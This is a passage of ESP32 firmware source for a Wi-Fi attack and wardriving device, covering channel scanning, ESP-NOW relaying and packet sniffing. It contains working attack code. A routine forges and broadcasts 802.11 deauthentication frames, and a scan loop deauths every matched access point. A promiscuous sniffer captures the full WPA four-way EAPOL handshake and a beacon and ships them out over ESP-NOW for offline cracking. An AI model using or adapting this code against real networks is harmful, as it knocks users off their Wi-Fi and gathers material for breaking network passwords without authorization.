  activeChannelCount = 0;
  channelIndex = 0;
  for (size_t i = 0; i < refScanCount; ++i)
    for (size_t s = 0; s < targetSSIDCount; ++s)
      if (targetSSIDs[s] == refScan[i].ssid) { addActiveChannel(refScan[i].channel); break; }
  if (activeChannelCount > 0) updateBandModeFromActiveChannels();
}

static void setChannelsFromRefScanForSsid(const String &ssid) {
  if (refScanCount == 0) return;
  activeChannelCount = 0;
  channelIndex = 0;
  for (size_t i = 0; i < refScanCount; ++i)
    if (ssid == refScan[i].ssid) addActiveChannel(refScan[i].channel);
}

static void setChannelsFromRefScanForBssid(const uint8_t *bssid) {
  if (refScanCount == 0) return;
  activeChannelCount = 0;
  channelIndex = 0;
  for (size_t i = 0; i < refScanCount; ++i)
    if (!memcmp(refScan[i].bssid, bssid, 6)) addActiveChannel(refScan[i].channel);
}


// ─────────────────────────────────────────────
// 13. ESP-NOW  (generic / wardriving)
// ─────────────────────────────────────────────
static bool ensureEspNow() {
  if (espNowReady) return true;
  setBandForChannel(kEspNowTxChannel);
  esp_wifi_set_channel(kEspNowTxChannel, WIFI_SECOND_CHAN_NONE);
  if (!espNowInited) {
    if (esp_now_init() != ESP_OK) {
      outPrintln("ERR|ESPNOW_INIT|0|code=INIT_FAIL|msg=esp_now_init_failed");
      return false;
    }
    espNowInited = true;
  }
  esp_now_register_send_cb(onDataSent);
  memset(&peerInfo, 0, sizeof(peerInfo));
  memcpy(peerInfo.peer_addr, espNowPeerMac, 6);
  peerInfo.channel = 0;
  peerInfo.encrypt = false;
  esp_err_t addRes = esp_now_add_peer(&peerInfo);
  if (addRes != ESP_OK) {
    if (esp_now_is_peer_exist(espNowPeerMac)) esp_now_del_peer(espNowPeerMac);
    peerInfo.ifidx = WIFI_IF_STA;
    addRes = esp_now_add_peer(&peerInfo);
    if (addRes != ESP_OK) {
      outPrintln("ERR|ESPNOW_INIT|0|code=ADD_PEER_FAIL|msg=esp_now_add_peer_failed");
      return false;
    }
  }
  espNowReady = true;
  return true;
}

static void sendEspNowAp(const struct_message &msg, uint8_t scanCh) {
  if (!ensureEspNow()) return;
  // Always TX on ch1 (2.4 GHz), then restore scan channel/band.
  setBandForChannel(kEspNowTxChannel);
  esp_wifi_set_channel(kEspNowTxChannel, WIFI_SECOND_CHAN_NONE);
  esp_now_register_send_cb(onDataSent);
  wardTxDone = false;
  wardTxOk   = false;
  unsigned long t0 = millis();
  if (esp_now_send(espNowPeerMac, (const uint8_t *)&msg, sizeof(msg)) == ESP_OK) {
    while (!wardTxDone && (millis() - t0 < 10UL)) {
      delay(1);
    }
    uint16_t pace = (wardTxPaceMs > 0) ? wardTxPaceMs : 1;
    while (millis() - t0 < pace) {
      delay(1);
    }
  }
  if (scanCh != kEspNowTxChannel) {
    setBandForChannel(scanCh);
    esp_wifi_set_channel(scanCh, WIFI_SECOND_CHAN_NONE);
  }
}

static void resetEspNow() {
  if (espNowInited) { esp_now_deinit(); espNowInited = false; }
  espNowReady = false;
}


// ─────────────────────────────────────────────
// 14. MULTI MODE: FRAGMENT QUEUE & ESP-NOW TX
// ─────────────────────────────────────────────
static void resetCaptureState() {
  firstEAPOLCaptured  = false;
  beaconCaptured      = false;
  allFramesCollected  = false;
  eapolFramesCaptured = 0;
  memset(apBSSID,         0, sizeof(apBSSID));
  memset(eapolFrames,     0, sizeof(eapolFrames));
  memset(eapolFrameLengths, 0, sizeof(eapolFrameLengths));
  memset(beaconFrame,     0, sizeof(beaconFrame));
  beaconFrameLength        = 0;
  fragmentQueueStart = fragmentQueueEnd = 0;
  isSending = false;
}

static void enqueueFragment(const uint8_t *data, size_t len) {
  if (len == 0 || len > ESPNOW_MAX_DATA_LEN) return;
  int next = (fragmentQueueEnd + 1) % FRAGMENT_QUEUE_SIZE;
  if (next == fragmentQueueStart) return;
  memcpy(fragmentQueue[fragmentQueueEnd].data, data, len);
  fragmentQueue[fragmentQueueEnd].len = len;
  fragmentQueueEnd = next;
}

static void onDataSent(const wifi_tx_info_t *, esp_now_send_status_t status) {
  fragTxDone = true;
  wardTxOk   = (status == ESP_NOW_SEND_SUCCESS);
  wardTxDone = true;
}

static void sendQueuedFragmentsOnCh1() {
  static const unsigned long kFragTxTimeoutMs = 200UL;
  // Always TX all queued fragments on 2.4 GHz ch1 before restoring scan channel.
  setBandForChannel(kEspNowTxChannel);
  esp_wifi_set_channel(kEspNowTxChannel, WIFI_SECOND_CHAN_NONE);
  isSending = true;
  while (fragmentQueueStart != fragmentQueueEnd) {
    size_t len = fragmentQueue[fragmentQueueStart].len;
    if (len == 0 || len > ESPNOW_MAX_DATA_LEN) {
      fragmentQueueStart = (fragmentQueueStart + 1) % FRAGMENT_QUEUE_SIZE;
      continue;
    }
    fragTxDone = false;
    esp_err_t res = esp_now_send(broadcastAddress, fragmentQueue[fragmentQueueStart].data, len);
    if (res != ESP_OK) {
      outPrintf("esp_now_send error %s (%d)\n", esp_err_to_name(res), res);
    } else {
      unsigned long t0 = millis();
      while (!fragTxDone && (millis() - t0 < kFragTxTimeoutMs)) {
        delay(1);
      }
    }
    fragmentQueueStart = (fragmentQueueStart + 1) % FRAGMENT_QUEUE_SIZE;
  }
  isSending = false;
  waitingForSendCompletion = false;
}

static void pushFragment(uint8_t frag, bool last, uint8_t boardID,
                         const uint8_t *payload, uint16_t plen) {
  if (plen == 0 || plen > MAX_FRAGMENT_SIZE) return;
  uint8_t  buf[ESPNOW_MAX_DATA_LEN];
  uint8_t *p = buf;
  *(uint16_t *)p = plen; p += 2;
  *p++ = frag;
  *p++ = (uint8_t)last;
  *p++ = boardID;
  memcpy(p, payload, plen);
  enqueueFragment(buf, 5 + plen);
}

static void queueFrameFragments(const uint8_t *data, uint16_t len, uint8_t boardID) {
  uint16_t sent = 0;
  uint8_t  f    = 0;
  while (sent < len) {
    uint16_t chunk = min<uint16_t>(MAX_FRAGMENT_SIZE, len - sent);
    bool     last  = (sent + chunk >= len);
    pushFragment(f++, last, boardID, data + sent, chunk);
    sent += chunk;
  }
}


// ─────────────────────────────────────────────
// 15. MULTI MODE: PROMISCUOUS / EAPOL SNIFFER
// ─────────────────────────────────────────────
static void extractBSSID(const uint8_t *pl, uint16_t fc, uint8_t *bssid) {
  uint8_t type   = (fc & 0x000C) >> 2;
  uint8_t toDS   = (fc & 0x0100) >> 8;
  uint8_t fromDS = (fc & 0x0200) >> 9;
  if (type == 0) {
    memcpy(bssid, pl + 16, 6);
  } else if (type == 2) {
    if      (!toDS && !fromDS) memcpy(bssid, pl + 16, 6);
    else if ( toDS && !fromDS) memcpy(bssid, pl + 4,  6);
    else if (!toDS &&  fromDS) memcpy(bssid, pl + 10, 6);
    else                       memset(bssid, 0, 6);
  } else {
    memset(bssid, 0, 6);
  }
}

static bool isBeacon(const wifi_promiscuous_pkt_t *pkt) {
  const uint8_t *pl  = pkt->payload;
  int            len = pkt->rx_ctrl.sig_len;
  if (len < 24) return false;
  uint16_t fc      = (pl[1] << 8) | pl[0];
  uint8_t  type    = (fc & 0x000C) >> 2;
  uint8_t  subtype = (fc & 0x00F0) >> 4;
  return (type == 0 && subtype == 8);
}

static bool isEAPOL(const wifi_promiscuous_pkt_t *pkt) {
  const uint8_t *pl  = pkt->payload;
  int            len = pkt->rx_ctrl.sig_len;
  if (len < 38) return false;
  uint16_t fc      = (pl[1] << 8) | pl[0];
  uint8_t  type    = (fc & 0x000C) >> 2;
  if (type != 2) return false;
  uint8_t subtype  = (fc & 0x00F0) >> 4;
  bool    hasQoS   = subtype & 0x08;
  int     hdr      = 24 + (hasQoS ? 2 : 0);
  return pl[hdr]   == 0xAA && pl[hdr+1] == 0xAA && pl[hdr+2] == 0x03
      && pl[hdr+6] == 0x88 && pl[hdr+7] == 0x8E;
}

static int getEAPOLMessageNumber(const uint8_t *pl, int len) {
  if (len < 60) return -1;
  uint16_t fc      = (pl[1] << 8) | pl[0];
  bool     hasQoS  = (fc & 0x0080);
  int      hdr_len = 24 + (hasQoS ? 2 : 0);
  int      eapol   = hdr_len + 8;
  if (len < eapol + 6) return -1;
  const uint8_t *ep        = pl + eapol;
  uint16_t       key_info  = (ep[5] << 8) | ep[6];
  bool install = key_info & (1 << 6);
  bool ack     = key_info & (1 << 7);
  bool mic     = key_info & (1 << 8);
  bool secure  = key_info & (1 << 9);
  if (!mic &&  ack && !install && !secure) return 1;
  if ( mic && !ack && !install && !secure) return 2;
  if ( mic &&  ack &&  install &&  secure) return 3;
  if ( mic && !ack && !install &&  secure) return 4;
  return -1;
}

static bool allEAPOLCaptured() {
  for (int i = 0; i < 4; ++i)
    if (eapolFrameLengths[i] == 0) return false;
  return true;
}

static void wifi_sniffer_packet_handler(void *buf, wifi_promiscuous_pkt_type_t) {
  if (allFramesCollected) return;
  auto          *pkt  = (wifi_promiscuous_pkt_t *)buf;
  const uint8_t *pl   = pkt->payload;
  int            len  = pkt->rx_ctrl.sig_len;
  if (len < 24 || len > MAX_FRAME_SIZE) return;
  uint16_t       fc   = (pl[1] << 8) | pl[0];
  uint8_t        bssid[6];
  extractBSSID(pl, fc, bssid);

  if (isEAPOL(pkt)) {
    int msgNum = getEAPOLMessageNumber(pl, len);
    if (msgNum < 1 || msgNum > 4) return;
    if (!firstEAPOLCaptured) { memcpy(apBSSID, bssid, 6); firstEAPOLCaptured = true; }
    if (mac_cmp(apBSSID, bssid) && eapolFrameLengths[msgNum - 1] == 0) {
      memcpy(eapolFrames[msgNum - 1], pl, len);
      eapolFrameLengths[msgNum - 1] = len;
      eapolFramesCaptured++;
    }
  } else if (isBeacon(pkt) && firstEAPOLCaptured
             && mac_cmp(apBSSID, bssid) && !beaconCaptured) {
    int realLen = len - 4;
    if (realLen <= 0 || realLen > MAX_FRAME_SIZE) return;
    memcpy(beaconFrame, pl, realLen);
    beaconFrameLength = realLen;
    beaconCaptured    = true;
  }

  if (firstEAPOLCaptured && allEAPOLCaptured() && beaconCaptured) {
    allFramesCollected = true;
  }
}

static void dispatchCapturedHandshake(uint8_t captureCh) {
  esp_wifi_set_promiscuous(false);
  outPrintln("=== 4 EAPOL + 1 Beacon -> preparation envoi ESP-NOW ===");

  if (!sniffSendEspNowEnabled) {
    outPrintln("=== ESP-NOW send disabled ===");
    resetCaptureState();
    if (captureCh > 0) {
      setBandForChannel(captureCh);
      esp_wifi_set_channel(captureCh, WIFI_SECOND_CHAN_NONE);
    }
    return;
  }

  uint8_t actualChan = (captureCh > 0) ? captureCh : (uint8_t)WiFi.channel();
  // Must match original slave_multi_C5 channelsListAll ordering (no ch14).
  static const uint8_t channelsAll[] = {
    1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13,
    36, 40, 44, 48, 52, 56, 60, 64,
    100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140,
    149, 153, 157, 161, 165
  };
  BOARD_ID = 0;
  for (size_t i = 0; i < sizeof(channelsAll); ++i)
    if (channelsAll[i] == actualChan) { BOARD_ID = i + 1; break; }

  // Switch to 2.4 GHz ch1 BEFORE initializing/sending ESP-NOW fragments,
  // and only restore the scan channel after every queued fragment has been sent.
  setBandForChannel(kEspNowTxChannel);
  esp_wifi_set_channel(kEspNowTxChannel, WIFI_SECOND_CHAN_NONE);

  fragmentQueueStart = fragmentQueueEnd = 0;
  isSending = false;
  if (espNowInited) {
    esp_now_deinit();
    espNowInited = false;
  }
  espNowReady = false;
  if (esp_now_init() == ESP_OK) {
    espNowInited = true;
    esp_now_register_send_cb(onDataSent);
    if (esp_now_is_peer_exist(broadcastAddress)) esp_now_del_peer(broadcastAddress);
    esp_now_peer_info_t pi = {};
    memcpy(pi.peer_addr, broadcastAddress, 6);
    pi.channel = 0;
    pi.encrypt = false;
    pi.ifidx   = WIFI_IF_STA;
    if (esp_now_add_peer(&pi) == ESP_OK) {
      queueFrameFragments(beaconFrame, beaconFrameLength, BOARD_ID);
      for (int i = 0; i < 4; ++i)
        queueFrameFragments(eapolFrames[i], eapolFrameLengths[i], BOARD_ID);
      waitingForSendCompletion = true;
      sendQueuedFragmentsOnCh1();
    } else {
      outPrintln("ERR|ESPNOW_SNIFF|0|code=ADD_PEER_FAIL|msg=esp_now_add_peer_failed");
    }
    esp_now_register_send_cb(nullptr);
  } else {
    outPrintln("ERR|ESPNOW_SNIFF|0|code=INIT_FAIL|msg=esp_now_init_failed");
  }

  resetCaptureState();
  if (actualChan > 0) {
    setBandForChannel(actualChan);
    esp_wifi_set_channel(actualChan, WIFI_SECOND_CHAN_NONE);
  }
}


// ─────────────────────────────────────────────
// 16. DEAUTH PACKET
// ─────────────────────────────────────────────
static void sendDeauthPacket(const uint8_t *bssid, uint8_t ch) {
  static const uint8_t tpl[26] PROGMEM = {
    0xC0, 0x00, 0x3A, 0x01,
    0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,
    0, 0, 0, 0, 0, 0,
    0, 0, 0, 0, 0, 0,
    0x00, 0x00, 0x07, 0x00
  };
  uint8_t pkt[26];
  memcpy_P(pkt, tpl, 26);
  memcpy(&pkt[10], bssid, 6);
  memcpy(&pkt[16], bssid, 6);
  setBandForChannel(ch);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  for (uint8_t i = 0; i < 10; ++i) {
    esp_wifi_80211_tx(WIFI_IF_STA, pkt, sizeof(pkt), false);
    delay(5);
  }
  flashLed(C_RED, 50);
}


// ─────────────────────────────────────────────
// 17. SCAN FUNCTIONS
// ─────────────────────────────────────────────
static void listLastScan() {
  outPrint("Last scan: "); outPrint((int)lastScanCount);
  outPrint(" AP(s) at "); outPrint((long)lastScanMs); outPrintln(" ms");
  outPrintln("idx | ch | rssi | auth | bssid | ssid");
  for (size_t i = 0; i < lastScanCount; ++i) {
    const ApInfo &ap = lastScan[i];
    char buf[18];
    sprintf(buf, "%02X:%02X:%02X:%02X:%02X:%02X",
            ap.bssid[0], ap.bssid[1], ap.bssid[2],
            ap.bssid[3], ap.bssid[4], ap.bssid[5]);
    outPrint((int)i);      outPrint(" | ");
    outPrint((int)ap.channel); outPrint(" | ");
    outPrint((int)ap.rssi);    outPrint(" | ");
    outPrint(security_to_string(ap.auth)); outPrint(" | ");
    outPrint(buf);             outPrint(" | ");
    outPrintln(ap.ssid);
  }
}

static void sendListFramed(const CmdFrame &cmd) {
  sendEvt(cmd, "LIST_HEADER",
          "count=" + String(lastScanCount) + "|ms=" + String(lastScanMs));
  for (size_t i = 0; i < lastScanCount; ++i) {
    const ApInfo &ap = lastScan[i];
    char buf[18];
    sprintf(buf, "%02X:%02X:%02X:%02X:%02X:%02X",
            ap.bssid[0], ap.bssid[1], ap.bssid[2],
            ap.bssid[3], ap.bssid[4], ap.bssid[5]);
    String line = "idx=" + String(i)
                + "|ch="   + String(ap.channel)
                + "|rssi=" + String(ap.rssi)
                + "|auth=" + String(security_to_string(ap.auth))
                + "|bssid="+ String(buf)
                + "|ssid=" + String(ap.ssid);
    sendEvt(cmd, "LIST_LINE", line);
  }
  sendEvt(cmd, "DONE", "");
}

static void scanOneChannelSilent(uint8_t ch) {
  setBandForChannel(ch);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  int n = WiFi.scanNetworks(false, true, false, 500, ch);
  lastScanCount = 0;
  lastScanMs    = millis();
  if (n > 0) {
    for (int i = 0; i < n && lastScanCount < MAX_APS; ++i) {
      ApInfo &ap = lastScan[lastScanCount++];
      memset(ap.ssid, 0, sizeof(ap.ssid));
      WiFi.SSID(i).toCharArray(ap.ssid, sizeof(ap.ssid));
      memcpy(ap.bssid, WiFi.BSSID(i), 6);
      ap.rssi    = WiFi.RSSI(i);
      ap.channel = (uint8_t)WiFi.channel(i);
      ap.auth    = WiFi.encryptionType(i);
    }
  }
}

static void scanAllSilent() {
  // FIX4: reset band state before channel=0 sweep to avoid missing 2.4/5 GHz APs.
  refScanCount = 0;
  refScanMs    = millis();
  esp_wifi_set_band(WIFI_BAND_2G);
  esp_wifi_set_band(WIFI_BAND_5G);
  int n = WiFi.scanNetworks(false, true, false, 800, 0);
  for (int i = 0; i < n && refScanCount < MAX_APS; ++i) {
    ApInfo &ap = refScan[refScanCount++];
    memset(ap.ssid, 0, sizeof(ap.ssid));
    WiFi.SSID(i).toCharArray(ap.ssid, sizeof(ap.ssid));
    memcpy(ap.bssid, WiFi.BSSID(i), 6);
    ap.rssi    = WiFi.RSSI(i);
    ap.channel = (uint8_t)WiFi.channel(i);
    ap.auth    = WiFi.encryptionType(i);
  }
  lastScanCount = 0;
  for (size_t i = 0; i < refScanCount && lastScanCount < MAX_APS; ++i)
    lastScan[lastScanCount++] = refScan[i];
  lastScanMs = refScanMs;
}

static void scanSelectedChannelsSilent() {
  lastScanCount = 0;
  lastScanMs    = millis();
  if (activeChannelCount == 0) return;
  for (size_t ci = 0; ci < activeChannelCount && lastScanCount < MAX_APS; ++ci) {
    uint8_t ch = activeChannels[ci];
    setBandForChannel(ch);
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    int n = WiFi.scanNetworks(false, true, false, 500, ch);
    if (n > 0) {
      for (int i = 0; i < n && lastScanCount < MAX_APS; ++i) {
        ApInfo &ap = lastScan[lastScanCount++];
        memset(ap.ssid, 0, sizeof(ap.ssid));
        WiFi.SSID(i).toCharArray(ap.ssid, sizeof(ap.ssid));
        memcpy(ap.bssid, WiFi.BSSID(i), 6);
        ap.rssi    = WiFi.RSSI(i);
        ap.channel = (uint8_t)WiFi.channel(i);
        ap.auth    = WiFi.encryptionType(i);
      }
    }
    WiFi.scanDelete();
  }
}


// ─────────────────────────────────────────────
// 18. DEAUTH MODE: performScanDeauth
// ─────────────────────────────────────────────
static void performScanDeauth(bool allowDeauth) {
  if (activeChannelCount == 0) return;
  uint8_t ch = activeChannels[channelIndex];
  // FIX1: set band AND channel explicitly before scan.
  setBandForChannel(ch);
  esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
  setLed(C_BLUE);

  int  n          = WiFi.scanNetworks(false, true, false, 500, ch);
  bool didDeauth  = false;
  lastScanCount   = 0;
  lastScanMs      = millis();

  if (n > 0) {
    for (int i = 0; i < n; ++i) {
      String          ssid   = WiFi.SSID(i);
      const uint8_t  *bssid  = WiFi.BSSID(i);
      int32_t         rssi   = WiFi.RSSI(i);
      wifi_auth_mode_t auth  = WiFi.encryptionType(i);
      uint8_t         realCh = (uint8_t)WiFi.channel(i);
      bool            isTarget = targetMatch(ssid, bssid);

      if ((targetSSIDSet || targetBSSIDSet || targetBSSIDCount > 0) && !isTarget) continue;

      if (lastScanCount < MAX_APS) {
        ApInfo &ap = lastScan[lastScanCount++];
        memset(ap.ssid, 0, sizeof(ap.ssid));
        ssid.toCharArray(ap.ssid, sizeof(ap.ssid));
        memcpy(ap.bssid, bssid, 6);
        ap.rssi    = rssi;
        ap.channel = realCh;
        ap.auth    = auth;
      }

      outPrintln("=== Access Point Information ===");
      outPrint("SSID: ");           outPrintln(ssid);
      outPrint("BSSID (MAC): ");    outPrintln(WiFi.BSSIDstr(i));
      outPrint("Security: ");       outPrintln(security_to_string(auth));
      outPrint("RSSI: ");           outPrint((int)rssi); outPrintln(" dBm");
      outPrint("Channel: ");        outPrintln((int)realCh);
      outPrintln("===============================");

      if (!allowDeauth) continue;
      if (already_seen_deauth(bssid)) {
        outPrintln(String("Already deauthed: ") + WiFi.BSSIDstr(i));
        continue;
      }
      save_mac_deauth(bssid);
      sendDeauthPacket(bssid, realCh);
      didDeauth = true;
    }
  }
  setLed(C_OFF);
  channelIndex = (channelIndex + 1) % activeChannelCount;
  t_lastScan   = millis();
  maybeSniffHandshakeAfterDeauth(didDeauth, ch);
}


// ─────────────────────────────────────────────
// 19. WARDRIVING SCAN (v1.1.0 BITMAP BATCH ENGINE)
// ─────────────────────────────────────────────
static int dfsLowFreqIndex(uint8_t ch) {
  if (ch < 100 || ch > 144 || ((ch - 100) % 4 != 0)) return -1;
  return (int)((ch - 100) / 4);
}

static void markDfsChannelHot(uint8_t ch, uint32_t nowMs) {
  int idx = dfsLowFreqIndex(ch);
  if (idx < 0 || (size_t)idx >= kDfsLowFreqCount) return;
  dfsHotActive[idx]     = true;
  dfsHotLastSeenMs[idx] = nowMs;
}

static bool isDfsChannelHot(uint8_t ch, uint32_t nowMs) {
  int idx = dfsLowFreqIndex(ch);
  if (idx < 0 || (size_t)idx >= kDfsLowFreqCount) return false;
  if (!dfsHotActive[idx]) return false;
  if (nowMs - dfsHotLastSeenMs[idx] >= kDfsHotTtlMs) {
    dfsHotActive[idx] = false;
    return false;
  }
  return true;
}

static void addChanMaskIfActive(uint8_t ch, uint16_t &mask2g, uint32_t &mask5g) {
  if (!channelInActive(ch)) return;
  uint32_t bit = CHANNEL_TO_BIT(ch);
  if (bit == 0 || bit == BIT(0)) return;
  if (ch <= 14) mask2g |= (uint16_t)bit;
  else          mask5g |= bit;
}

static bool buildNextWardBatch(uint16_t &mask2g, uint32_t &mask5g, uint8_t &repCh) {
  mask2g = 0;
  mask5g = 0;
  repCh  = 0;
  if (activeChannelCount == 0) return false;

  static const uint8_t kGrp2gCore[] = { 1, 6, 11, 2, 3, 4 };
  static const uint8_t kGrp2gRest[] = { 5, 7, 8, 9, 10, 12, 13, 14 };
  static const uint8_t kGrp5gU1[]   = { 36, 40, 44, 48 };
  static const uint8_t kGrp5gU3[]   = { 149, 153, 157, 161, 165 };
  static const uint8_t kGrp5gU2[]   = { 52, 56, 60, 64 };
  static const uint8_t kGrp5gDfsA[] = { 100, 104, 108, 112 };
  static const uint8_t kGrp5gDfsB[] = { 116, 120, 124, 128 };
  static const uint8_t kGrp5gDfsC[] = { 132, 136, 140, 144 };
  static const uint8_t kGrp5gDfsAll[kDfsLowFreqCount] = {
    100, 104, 108, 112, 116, 120, 124, 128, 132, 136, 140, 144
  };

  const uint8_t totalSteps = (wardScanMode == WARD_SCAN_FAST) ? 6 : 8;
  uint32_t nowMs = millis();

  for (uint8_t tries = 0; tries < totalSteps; ++tries) {
    uint8_t step = wardBatchStep;
    if (step == 0) {
      if (wardCycleStartMs != 0) {
        lastWardCycleMs = nowMs - wardCycleStartMs;
      }
      wardCycleStartMs = nowMs;
    }
    wardBatchStep = (uint8_t)((step + 1) % totalSteps);

    mask2g = 0;
    mask5g = 0;
    repCh  = 0;

    auto addGroup = [&](const uint8_t *arr, size_t len) {
      for (size_t i = 0; i < len; ++i) {
        if (channelInActive(arr[i])) {
          addChanMaskIfActive(arr[i], mask2g, mask5g);
          if (repCh == 0) repCh = arr[i];
        }
      }
    };

    if (step == 0) {
      addGroup(kGrp2gCore, sizeof(kGrp2gCore));
    } else if (step == 1) {
      addGroup(kGrp2gRest, sizeof(kGrp2gRest));
    } else if (step == 2) {
      addGroup(kGrp5gU1, sizeof(kGrp5gU1));
    } else if (step == 3) {
      addGroup(kGrp5gU3, sizeof(kGrp5gU3));
    } else if (step == 4) {
      addGroup(kGrp5gU2, sizeof(kGrp5gU2));
    } else if (wardScanMode == WARD_SCAN_FAST && step == 5) {
      // Interleave with hard batch cap <= kMaxFastDfsPerBatch (4 ch <= 480ms):
      // prioritize promoted hot DFS channels (round-robin), then up to 2 cold DFS channels.
      uint8_t totalAdded = 0;
      for (size_t scanned = 0; scanned < kDfsLowFreqCount && totalAdded < kMaxFastDfsPerBatch; ++scanned) {
        size_t idx = dfsHotCursor % kDfsLowFreqCount;
        dfsHotCursor = (dfsHotCursor + 1) % kDfsLowFreqCount;
        uint8_t ch = kGrp5gDfsAll[idx];
        if (channelInActive(ch) && isDfsChannelHot(ch, nowMs)) {
          addChanMaskIfActive(ch, mask2g, mask5g);
          if (repCh == 0) repCh = ch;
          totalAdded++;
        }
      }
      uint8_t coldAdded = 0;
      for (size_t scanned = 0; scanned < kDfsLowFreqCount && coldAdded < 2 && totalAdded < kMaxFastDfsPerBatch; ++scanned) {
        size_t idx = dfsColdCursor % kDfsLowFreqCount;
        dfsColdCursor = (dfsColdCursor + 1) % kDfsLowFreqCount;
        uint8_t ch = kGrp5gDfsAll[idx];
        if (!channelInActive(ch)) continue;
        if (isDfsChannelHot(ch, nowMs)) continue;
        addChanMaskIfActive(ch, mask2g, mask5g);
        if (repCh == 0) repCh = ch;
        coldAdded++;
        totalAdded++;
      }
    } else if (step == 5) {
      addGroup(kGrp5gDfsA, sizeof(kGrp5gDfsA));
    } else if (step == 6) {
      addGroup(kGrp5gDfsB, sizeof(kGrp5gDfsB));
    } else if (step == 7) {
      addGroup(kGrp5gDfsC, sizeof(kGrp5gDfsC));
    }

    if (mask2g != 0 || mask5g != 0) return true;
  }
  return false;
}

static int runWardBitmapScan(uint16_t mask2g, uint32_t mask5g) {
  if (mask2g == 0 && mask5g == 0) return 0;
  esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);

  wifi_scan_config_t cfg = {};
  cfg.ssid                 = nullptr;
  cfg.bssid                = nullptr;
  cfg.channel              = 0;  // Must be 0 for channel_bitmap
  cfg.show_hidden          = true;
  cfg.scan_type            = WIFI_SCAN_TYPE_ACTIVE;
  cfg.scan_time.active.min = wardActiveMinMs;
  cfg.scan_time.active.max = wardActiveMaxMs;
  cfg.scan_time.passive    = wardPassiveMs;  // Passive/DFS channels strictly passive per regulatory rules
  cfg.home_chan_dwell_time = 0;
  // bit0=1 explicitly bypasses the unused band; bit0=0 scans bits 1..N
  cfg.channel_bitmap.ghz_2_channels = (mask2g != 0) ? mask2g : (uint16_t)BIT(0);
  cfg.channel_bitmap.ghz_5_channels = (mask5g != 0) ? mask5g : (uint32_t)BIT(0);

  esp_err_t err = esp_wifi_scan_start(&cfg, true);
  if (err != ESP_OK) {
    esp_wifi_clear_ap_list();
    return -1;
  }

  uint16_t count = kWardScanBufCap;
  err = esp_wifi_scan_get_ap_records(&count, gWardScanBuf);
  if (err != ESP_OK) {
    esp_wifi_clear_ap_list();
    return -1;
  }
  return (int)count;
}

static int sendWardBatchOverEspNow(int nFound, uint8_t repCh, bool sendOverEspNow) {
  if (nFound <= 0) return 0;
  if (nFound > (int)kWardScanBufCap) nFound = (int)kWardScanBufCap;
  uint32_t nowMs = millis();

  // Filter new/eligible APs (gWardScanBuf is already sorted by RSSI descending by ESP-IDF)
  uint16_t txCount = 0;
  for (int i = 0; i < nFound && txCount < kWardScanBufCap; ++i) {
    const wifi_ap_record_t &ap = gWardScanBuf[i];
    if (ap.primary >= 100 && ap.primary <= 144) {
      markDfsChannelHot(ap.primary, nowMs);
    }
    if (!shouldSendWardAp(ap.bssid, ap.rssi, nowMs)) continue;
    gWardTxIndices[txCount++] = (uint8_t)i;
  }

  if (txCount == 0) return 0;

  int sent = 0;
  if (!sendOverEspNow) {
    for (uint16_t k = 0; k < txCount; ++k) {
      const wifi_ap_record_t &ap = gWardScanBuf[gWardTxIndices[k]];
      recordWardApSent(ap.bssid, ap.rssi, nowMs);
    }
    return 0;
  }

  if (!ensureEspNow()) return 0;

  // Snapshot epoch before switching to ch1: any re-entrant serial command that mutates
  // Wi-Fi channel/ESP-NOW peer/scan state increments gWardStateEpoch and aborts this batch.
  uint32_t batchEpoch = gWardStateEpoch;

  // Single channel switch to 2.4 GHz ch1 for the entire batch
  setBandForChannel(kEspNowTxChannel);
  esp_wifi_set_channel(kEspNowTxChannel, WIFI_SECOND_CHAN_NONE);
  esp_now_register_send_cb(onDataSent);

  for (uint16_t k = 0; k < txCount; ++k) {
    if (!scanRunning || !wardEnabled || gWardStateEpoch != batchEpoch) break;
    const wifi_ap_record_t &ap = gWardScanBuf[gWardTxIndices[k]];

    struct_message msg = {};
    snprintf(msg.bssid, sizeof(msg.bssid), "%02X:%02X:%02X:%02X:%02X:%02X",
             ap.bssid[0], ap.bssid[1], ap.bssid[2],
             ap.bssid[3], ap.bssid[4], ap.bssid[5]);
    sanitizeSsid(ap.ssid, msg.ssid, sizeof(msg.ssid));
    authToShortString(ap.authmode).toCharArray(msg.encryptionType, sizeof(msg.encryptionType));
    uint8_t apCh = (ap.primary > 0) ? ap.primary : repCh;
    msg.channel  = (int32_t)apCh;
    msg.rssi     = (int32_t)ap.rssi;
    msg.boardID  = (int)apCh;

    wardTxDone = false;
    wardTxOk   = false;
    unsigned long tSendStart = millis();
    esp_err_t txErr = esp_now_send(espNowPeerMac, (const uint8_t *)&msg, sizeof(msg));
    if (txErr == ESP_OK) {
      // Never call readSerialLines() while ESP-NOW TX is in flight (prevents channel/peer mutation)
      while (!wardTxDone && (millis() - tSendStart < 10UL)) {
        delay(1);
      }
      bool deliveryOk = (!wardTxDone) || wardTxOk;
      if (deliveryOk) {
        recordWardApSent(ap.bssid, ap.rssi, millis());
        sent++;
        apSentTotal++;
        outPrintf("WARD|scan_ch=%u|ap_ch=%ld|rssi=%ld|enc=%s|bssid=%s|ssid=%s\n",
                  (unsigned)apCh, (long)msg.channel, (long)msg.rssi,
                  msg.encryptionType, msg.bssid, msg.ssid);
      }

      if (k + 1 < txCount && wardTxPaceMs > 0) {
        while ((millis() - tSendStart < wardTxPaceMs)
               && scanRunning && wardEnabled && gWardStateEpoch == batchEpoch) {
          readSerialLines();
          delay(1);
        }
      }
    }
    if (gWardStateEpoch != batchEpoch || !scanRunning || !wardEnabled) break;
    readSerialLines();
  }
  return sent;
}

static int performWardBatchScan(bool sendOverEspNow, const CmdFrame *origin) {
  uint16_t mask2g = 0;
  uint32_t mask5g = 0;
  uint8_t  repCh  = 0;
  if (!buildNextWardBatch(mask2g, mask5g, repCh)) return 0;

  setLed(C_BLUE);
  int n = runWardBitmapScan(mask2g, mask5g);
  readSerialLines();

  int sent = 0;
  if (n > 0 && (!sendOverEspNow || (scanRunning && wardEnabled))) {
    sent = sendWardBatchOverEspNow(n, repCh, sendOverEspNow);
  }

  if (sendOverEspNow) {
